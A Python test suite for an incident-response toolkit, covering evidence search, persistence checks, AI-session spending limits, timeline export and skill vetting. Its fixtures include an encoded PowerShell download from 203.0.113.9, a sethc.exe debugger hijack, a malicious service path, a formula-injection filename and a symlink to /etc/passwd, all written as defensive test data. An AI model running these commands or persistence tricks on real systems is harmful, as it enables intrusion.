"""python -m unittest discover -s sift/tests"""
import importlib.util, json, os, sys, tempfile, unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent.parent))
import spending

PRICES = spending.Prices(Path(__file__).parent.parent / "prices.json")


def reply(id, model="claude-opus-5-6", i=0, w5=0, w1=0, r=0, o=0):
    return json.dumps({"type": "assistant", "message": {"id": id, "model": model, "usage": {"input_tokens": i, "cache_creation_input_tokens": w5 + w1, "cache_read_input_tokens": r, "output_tokens": o,
                       "cache_creation": {"ephemeral_5m_input_tokens": w5, "ephemeral_1h_input_tokens": w1}}}}) + "\n"


PLASO = Path(__file__).parent.parent / "rir-plaso"


def plaso_file(path, records):
    """A small .plaso file, in plaso's own layout. Each record: its fields, its times, and the file it came from."""
    import sqlite3, zlib
    db = sqlite3.connect(path)
    db.executescript("""create table metadata(key text, value text); insert into metadata values('serialization_format','json'),('compression_format','zlib');
        create table event_data_stream(_identifier integer primary key, path_spec text, sha256_hash text); create table event_data(_identifier integer primary key, _data blob);
        create table event(_identifier integer primary key, _event_data_identifier text, timestamp int, timestamp_desc text)""")
    for n, (fields, times, source) in enumerate(records, 1):
        db.execute("insert into event_data_stream values(?,?,?)", (n, json.dumps({"type_indicator": "NTFS", "location": source, "mft_entry": n}), "ab" * 32))
        db.execute("insert into event_data values(?,?)", (n, zlib.compress(json.dumps({"__type__": "AttributeContainer", "_event_data_stream_identifier": f"event_data_stream.{n}", **fields}).encode())))
        for t in times: db.execute("insert into event(_event_data_identifier,timestamp,timestamp_desc) values(?,?,?)", (f"event_data.{n}", t, "Creation Time"))
    db.commit(); db.close()


class Plaso(unittest.TestCase):
    def test_build_search_and_persistence(self):
        import subprocess
        T, HKLM = 1_600_485_600_000_000, "HKEY_LOCAL_MACHINE\\"; xml = lambda eid, log, data: f"<Event><System><Provider Name='P'/><EventID>{eid}</EventID><Channel>{log}</Channel></System><EventData>{data}</EventData></Event>"
        logon = lambda n, ip, x="": ({"data_type": "windows:evtx:record", "event_identifier": 4624, "record_number": n, "xml_string": xml(4624, "Security", f"<Data Name='IpAddress'>{ip}</Data>{x}")}, [T + n, T + n], "\\Security.evtx")
        value = lambda key, *v: ({"data_type": "windows:registry:key_value", "key_path": key, "values": [{"__type__": "tuple", "values": list(x)} for x in v]}, [T], "\\SOFTWARE")
        with tempfile.TemporaryDirectory() as d:
            d = Path(d); (d / "ev").mkdir(); env = {**os.environ, "RIR_PLASO_DIR": str(d / "db")}
            do = lambda *a, ok=0: (lambda r: (self.assertEqual(r.returncode, ok, r.stdout + r.stderr), r.stdout + r.stderr)[1])(subprocess.run([sys.executable, "-B", str(PLASO), *map(str, a)], env=env, capture_output=True, text=True))
            plaso_file(d / "ev/PC1.plaso", [logon(1, "10.0.0.5"), logon(2, "10.0.0.5"), logon(3, "203.0.113.9", "<Data>100%_x</Data>"), logon(4, "broken", "<Data>&bad</Data>"),
                ({"data_type": "windows:registry:service", "key_path": HKLM + "System\\ControlSet001\\Services\\Old", "name": "Old", "image_path": "svchost.exe"}, [T - 10**12], "\\SYSTEM"),
                ({"data_type": "windows:registry:service", "key_path": HKLM + "System\\ControlSet001\\Services\\Bad", "name": "Bad", "image_path": "C:\\Temp\\bad.exe"}, [T], "\\SYSTEM"),
                ({"data_type": "windows:registry:service", "key_path": HKLM + "System\\ControlSet002\\Services\\Bad", "name": "Bad", "image_path": "C:\\Temp\\bad.exe"}, [T], "\\SYSTEM"),
                value(HKLM + "Software\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe", ("Debugger", "REG_SZ", "cmd.exe"), ("Other", "REG_SZ", "no")), value(HKLM + "Software\\X"),
                ({"data_type": "fs:stat:ntfs", "name": "a.lnk", "path_hints": ["\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk"]}, [T], "\\$MFT"), ({"data_type": "no:time"}, [], "\\x")])
            out = do("build", d / "ev"); self.assertIn("PC1: 11 records, 14 times", out); self.assertIn("'event log records with broken XML': 1", out); self.assertIn("already indexed", do("build", d / "ev"))
            out = do("search", "pc1", "--event", "4624", "--text", "10.0.0.5"); self.assertIn("2 records match, with 4 times", out); self.assertEqual(out.count("id="), 2)      # the same time twice is one line
            self.assertIn("1 records match", do("search", "PC1", "--text", "100%_x")); self.assertIn("0 records match", do("search", "PC1", "--text", "100x_x")); self.assertIn("4 records match", do("search", "PC1", "--channel", "security"))
            self.assertRegex(do("search", "PC1", "--event", "4624", "--count-by", "IpAddress"), r" 2 .* 10\.0\.0\.5"); self.assertIn("wasn't collected", do("search", "PC1", "--type", "windows:prefetch*")); self.assertIn("2 records match", do("search", "PC1", "--text", "C:\\Temp\\bad.exe"))
            self.assertIn("1 records match", do("search", "PC1", "--type", "windows:registry:service", "--to", "2020-09-15")); self.assertIn('"Bad"', do("get", "PC1", 6)); self.assertIn("No single host", do("types", "NOPE", ok=1))
            p = {x.split(":")[0]: x for x in do("persistence", "PC1").split("\n## ")[1:]}; table = json.loads((PLASO.parent.parent / "mcp/persistence.json").read_text()); self.assertEqual(set(p), set(table))
            self.assertIn("ENTRIES: 2 different", p["services"]); self.assertLess(p["services"].index("Bad"), p["services"].index("Old")); self.assertIn("sethc.exe | Debugger: cmd.exe |", p["program_hijacks"]); self.assertIn("Startup\\a.lnk", p["startup_folders"])
            self.assertIn("NO_ENTRIES", p["winlogon"]); self.assertIn("NO_ENTRIES", p["accounts"]); self.assertIn("COULD_NOT_CHECK", p["wmi"]); self.assertIn("COULD_NOT_CHECK", p["remote_access"]); self.assertIn("COULD_NOT_CHECK", p["run_keys_users"])
            self.assertIn("ENTRIES: 1 different", do("persistence", "PC1", "--place", "services", "--to", "2020-09-15"))
            (d / "ev/BAD.plaso").write_bytes(b"not a database"); self.assertIn("BAD: FAILED", do("build", d / "ev", ok=1)); self.assertFalse((d / "db/BAD.db").exists()); self.assertIn("PC1 ", do("hosts"))


class T(unittest.TestCase):
    def setUp(self):
        self.d = Path(tempfile.mkdtemp()); self.p = self.d / ".claude/projects/-cases"; (self.p / "s1/subagents").mkdir(parents=True); self.kept = self.d / "kept.jsonl"
    def meter(self): m = spending.Meter(self.d, os.getuid(), self.kept, PRICES); m.read(); return m

    def test_counts_each_reply_once(self):
        """A reply is written once per block, and its output count grows. A helper agent has its own file."""
        (self.p / "s1.jsonl").write_text(reply("a", i=10, o=1) + reply("a", i=10, o=1_000_000) + '{"type":"user"}\n' + reply("x", model="<synthetic>", o=9))
        (self.p / "s1/subagents/agent-1.jsonl").write_text(reply("b", model="claude-sonnet-5-6", r=10_000_000)); m = self.meter(); (self.p / "s2.jsonl").write_text(reply("a", i=10, o=1_000_000) + reply("c", w5=1_000_000, w1=1_000_000))
        m.read(); self.assertEqual(m.totals("s1"), {"claude-opus-5-6": {"replies": 1, "tokens": [10, 0, 0, 0, 1_000_000], "usd": 20.0}, "claude-sonnet-5-6": {"replies": 1, "tokens": [0, 0, 0, 10_000_000, 0], "usd": 1.0}})
        self.assertEqual(m.totals("s2")["claude-opus-5-6"]["usd"], 13.0); self.assertAlmostEqual(m.spent(), 34.0, 3)                         # 5 + 8, and "a" isn't counted again in a copied session

    def test_only_reads_what_is_new_and_whole(self):
        f = self.p / "s1.jsonl"; line = reply("a", o=1_000_000); f.write_text(line[:80]); m = self.meter(); self.assertEqual(m.spent(), 0)
        f.write_text(line); m.read(); self.assertEqual(m.spent(), 20)
        with open(f, "a") as out: out.write(reply("b", o=1_000_000))
        m.read(); self.assertEqual(m.spent(), 40)

    def test_deleting_the_file_changes_nothing(self):
        (self.p / "s1.jsonl").write_text(reply("a", o=1_000_000)); self.meter(); (self.p / "s1.jsonl").unlink(); self.assertEqual(self.meter().spent(), 20)

    def test_links_and_other_peoples_files_are_ignored(self):
        other = self.d / "other.jsonl"; other.write_text(reply("a", o=1_000_000)); (self.p / "link.jsonl").symlink_to(other); os.mkfifo(self.p / "pipe.jsonl"); (self.p / "bad.jsonl").write_text('{"usage" broken\n{"message": {"usage": 5}}\n')
        self.assertEqual(self.meter().spent(), 0); self.assertEqual(spending.Meter(self.d, 12345, self.d / "k2", PRICES).replies, {})

    def test_unknown_model_counts_at_the_highest_price(self):
        (self.p / "s1.jsonl").write_text(reply("a", model="claude-next-9", o=1_000_000) + reply("b", model="claude-haiku-4-5-20251001", o=1_000_000)); t = self.meter().totals()
        self.assertEqual((t["claude-next-9"]["usd"], t["claude-haiku-4-5-20251001"]["usd"]), (40.0, 5.0)); self.assertIn("unknown", t["claude-next-9"]["price"])

    def test_verdict(self):
        v = lambda tool, spent, limit=10, event="PreToolUse": spending.verdict({"hook_event_name": event, "tool_name": tool}, spent, limit)
        self.assertIsNone(v("Bash", 8.99)); self.assertIn("writing up", v("Bash", 9)); self.assertIn("writing up", v("mcp__rocketir__run_query", 9.5)); self.assertIsNone(v("mcp__rocketir__record_finding", 9.5)); self.assertIsNone(v("mcp__rocketir__close_item", 9.5))
        self.assertIn("limit reached", v("mcp__rocketir__record_finding", 10)); self.assertIn("limit reached", v("", 10, event="UserPromptSubmit")); self.assertIsNone(v("", 9.5, event="UserPromptSubmit")); self.assertIsNone(v("", 99, event="Stop")); self.assertIsNone(v("Bash", 99, 0))

    def test_output_size_and_errors_are_noted(self):
        spec = importlib.util.spec_from_file_location("call_log", Path(__file__).parent.parent / "call-log.py"); m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)
        done = lambda said: m.came_back({"hook_event_name": "PostToolUse", "tool_response": said})
        self.assertEqual(done({"stdout": "h\u00e9llo", "stderr": "xx", "interrupted": False}), {"output_bytes": 8}); self.assertEqual(done("abc"), {"output_bytes": 3}); self.assertEqual(done({"stdout": None}), {"output_bytes": 0})
        self.assertEqual(done([{"type": "text", "text": "a"}])["output_bytes"], len('[{"type": "text", "text": "a"}]')); self.assertEqual(done("\ud800")["output_bytes"], 1); self.assertEqual(m.came_back({"hook_event_name": "PreToolUse"}), {})
        self.assertEqual(m.came_back({"hook_event_name": "PostToolUseFailure", "error": "e" * 900}), {"output_bytes": 900, "error": "e" * 500}); self.assertIn("error", m.came_back({"hook_event_name": "PostToolUseFailure"}))
        self.assertLessEqual(len(json.dumps(m.came_back({"hook_event_name": "PostToolUseFailure", "error": "\u00e9" * 900})["error"])), 800)

    def test_scripts_without_saving_get_a_reminder(self):
        spec = importlib.util.spec_from_file_location("call_log", Path(__file__).parent.parent / "call-log.py"); m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)
        did = lambda tool, who="ann", **k: m.reminder(who, {"hook_event_name": "PostToolUse", "tool_name": tool, "session_id": "s1", **k})
        self.assertFalse(any(did("Bash") for _ in range(40))); did("mcp__rocketir__recall")      # no reminder while memory is off
        self.assertFalse(any(did("Bash") for _ in range(11))); self.assertIsNone(did("Read")); self.assertIsNone(did("Bash", "bob")); self.assertIsNone(did("Bash", agent_type="finding-skeptic")); self.assertIsNone(did("Bash", hook_event_name="PreToolUse"))
        self.assertIn("12 commands", did("Bash")); self.assertIsNone(did("Bash")); did("mcp__rocketir__remember_event"); self.assertFalse(any(did("Bash") for _ in range(11))); self.assertTrue(did("Bash"))
        self.assertFalse(any(did("Bash") for _ in range(11))); self.assertIn("24 commands", did("Bash"))

    def test_the_hook_passes_a_reminder_on_and_still_blocks(self):
        import socket, subprocess, threading
        hook, path = Path(__file__).parent.parent / "audit-hook.py", str(self.d / "s")
        def ask(answer):
            s = socket.socket(socket.AF_UNIX); s.bind(path); s.listen()
            def serve():
                c, _ = s.accept()
                while c.recv(4096): pass
                c.sendall(answer); c.close()
            t = threading.Thread(target=serve); t.start(); p = subprocess.run([sys.executable, str(hook)], input=b"{}", capture_output=True, env={"RIR_CALL_LOG": path}); t.join(); s.close(); os.unlink(path); return p
        p = ask(b"note Save it"); self.assertEqual(p.returncode, 0); self.assertEqual(json.loads(p.stdout)["hookSpecificOutput"], {"hookEventName": "PostToolUse", "additionalContext": "Save it"})
        self.assertEqual((ask(b"ok").returncode, ask(b"ok").stdout), (0, b"")); self.assertEqual(ask(b"no spent").returncode, 2); self.assertEqual(ask(b"").returncode, 2); self.assertFalse(json.loads(ask(b"stop spent").stdout)["continue"])


class TimelineAndSkills(unittest.TestCase):
    def setUp(self):
        import subprocess
        self.tmp = tempfile.TemporaryDirectory(); self.d = Path(self.tmp.name); self.addCleanup(self.tmp.cleanup); here = PLASO.parent
        self.env = {**os.environ, "RIR_PLASO_DIR": str(self.d / "db"), "RIR_SKILLS": str(self.d / "etc/skills")}; (self.d / "ev").mkdir(); (self.d / "etc").mkdir()
        def do(tool, *a, ok=0, say=""):
            r = subprocess.run([sys.executable, "-B", str(here / tool), *map(str, a)], env=self.env, capture_output=True, text=True, input=say, cwd=self.d); self.assertEqual(r.returncode, ok, r.stdout + r.stderr); return r.stdout + r.stderr
        self.do = do

    def rows(self, *rows, ok=0, **more):
        (self.d / "t.json").write_text(json.dumps({"rows": rows, **more})); return self.do("rir-timeline", "build", self.d / "t.json", ok=ok)

    def test_timeline_copies_the_raw_event_and_refuses_what_it_does_not_say(self):
        import base64, zipfile
        T = 1_600_485_600_123_000; command = base64.b64encode("iwr http://203.0.113.9/a.bin".encode("utf-16-le")).decode()
        xml = f"<Event><System><EventID>4688</EventID><Channel>Security</Channel></System><EventData><Data Name='CommandLine'>powershell -enc {command}</Data><Data Name='P'>C:\\Temp\\a&amp;b.exe</Data></EventData></Event>"
        plaso_file(self.d / "ev/PC1.plaso", [({"data_type": "windows:evtx:record", "event_identifier": 4688, "record_number": 7, "xml_string": xml}, [T, T], "\\Security.evtx"),
            ({"data_type": "fs:stat:ntfs", "name": "=1+1.txt", "path_hints": ["\\Temp\\=1+1.txt"]}, [T - 10**6], "\\$MFT"), ({"data_type": "x:long", "text": "y" * 40_000}, [T + 10**6], "\\x"), ({"data_type": "x:none"}, [], "\\x")])
        self.do("rir-plaso", "build", self.d / "ev"); row = lambda i, what, status="confirmed", **k: {"plaso": "pc1", "id": i, "what": what, "status": status, **k}
        out = self.rows(row(3, "A long record was written"), row(1, r"Command run from C:\Temp\a&b.exe fetches http://203.0.113.9/a.bin", finding="P-1"), row(2, "File =1+1.txt appeared in Temp"),
                        {"at": "2020-09-19T03:00:00Z", "host": "PC2", "what": "Somebody logged on here", "status": "suspected", "why": "The log was cleared"}, findings={"P-1": "Download"})
        self.assertIn("4 rows, 3 confirmed, 1 suspected, 3 without a finding", out)
        for bad, why in ((row(1, "Command run by evil.exe from 203.0.113.99"), "doesn't contain 203.0.113.99, evil.exe"), (row(1, "Seen as event 4624 here"), "doesn't contain 4624"), (row(4, "It has no time at all"), "has no time"), (row(9, "There is no such record"), "no record 9"),
                         (row(1, "Somebody did this by hand", "suspected"), "needs \"why\""), ({"at": "2020-09-19T03:00:00Z", "host": "PC2", "what": "Somebody logged on here", "status": "confirmed"}, "can only be suspected"), (row(1, "Command was run", finding="P-2"), "P-2"), (row(1, "Command was run", raw="mine"), "unknown field raw")):
            before = (self.d / "t.xlsx").read_bytes(); self.assertIn(why, self.rows(bad, ok=1)); self.assertEqual(before, (self.d / "t.xlsx").read_bytes())
        try: import openpyxl
        except ImportError: openpyxl = None
        if openpyxl:
            book = openpyxl.load_workbook(self.d / "t.xlsx"); s = book["Timeline"]; self.assertEqual([c.value for c in s[1]], ["Timestamp (UTC)", "Data type", "Finding or event description", "Confirmed or suspected", "Raw event log", "Finding ID"])
            self.assertEqual([c.value for c in s[4]], ["2020-09-19 03:20:00.123", "Security 4688", r"[pc1] Command run from C:\Temp\a&b.exe fetches http://203.0.113.9/a.bin", "Confirmed", xml, "P-1"]); self.assertEqual(s["A2"].value, "2020-09-19 03:00:00.000"); self.assertTrue(all(c.data_type == "s" for r in s for c in r if c.value))
            self.assertIn("cut here, 40,", s["E5"].value)
            s["E4"] = "changed"; s["D2"] = "Confirmed"; s["A3"] = "2020-09-19 03:20:09.000"; book.save(self.d / "edited.xlsx")          # also the way Excel writes it
            out = self.do("rir-timeline", "check", self.d / "edited.xlsx", ok=1); self.assertIn("the raw event was changed", out); self.assertIn("it has no record", out); self.assertIn("isn't in the record", out)
        self.assertIn("4 rows read again from the evidence, 3 of them confirmed. Times", self.do("rir-timeline", "check", self.d / "t.xlsx"))
        with zipfile.ZipFile(self.d / "t.xlsx") as z: self.assertNotIn(b"<f>", z.read("xl/worksheets/sheet1.xml"))

    def test_only_a_clean_approved_skill_is_installed(self):
        folder = self.d / "host-summary"; folder.mkdir(); text = "---\nname: host-summary\ndescription: Makes a one-page summary of a host. Use when asked for a host summary.\n---\n# Host summary\nWrite output/HOST.md.\n"
        put = lambda t: (folder / "SKILL.md").write_text(t); put(text); self.assertIn("no problems", self.do("rir-skill", "check", folder))
        for bad, why in (("Look at 10.0.0.5", "an address"), ("As in ir-2026-0001", "a case number"), ("See F-1a2b3c4d", "a finding"), ("Start with WS-07", "computer's name"), ("Hidden\u200bword", "hidden character"), ("a" * 40, "a hash"), ("Ask https://x.example/a", "a web address")):
            put(text + bad); self.assertIn(why, self.do("rir-skill", "check", folder, ok=1)); self.assertIn(why, self.do("rir-skill", "add", folder, ok=1, say="y\n"))
        put(text.replace("\n---\n#", "\nallowed-tools: Bash\n---\n#")); self.assertIn("only name and description", self.do("rir-skill", "check", folder, ok=1)); put(text)
        (folder / "x.sh").write_text("id"); self.assertIn("only .md", self.do("rir-skill", "check", folder, ok=1)); (folder / "x.sh").unlink()
        (folder / "x.md").symlink_to("/etc/passwd"); self.assertIn("Can't use", self.do("rir-skill", "add", folder, ok=1, say="y\n")); (folder / "x.md").unlink()
        self.assertIn("Nothing was installed", self.do("rir-skill", "add", folder, ok=1, say="n\n")); self.assertEqual(self.do("rir-skill", "list"), "")
        self.assertIn("Write output/HOST.md", self.do("rir-skill", "add", folder, say="y\n")); put(text + "More.\n"); self.assertIn("Replace host-summary", self.do("rir-skill", "add", folder, say="y\n")); self.assertIn("one-page", self.do("rir-skill", "list"))
        self.assertIn("More.", (self.d / "etc/skills/host-summary/SKILL.md").read_text()); self.do("rir-skill", "remove", "host-summary", say="y\n"); self.assertEqual(self.do("rir-skill", "list"), "")

    def test_our_own_skills_pass_and_agents_cannot_load_their_drafts(self):
        for s in (PLASO.parent / "skills").iterdir(): self.assertIn("no problems", self.do("rir-skill", "check", s))
        s = json.loads((PLASO.parent / "managed-settings.json").read_text()); self.assertEqual(s["strictPluginOnlyCustomization"], ["skills"]); self.assertTrue(s["disableBundledSkills"] and s["disableSkillShellExecution"])


if __name__ == "__main__":
    unittest.main()
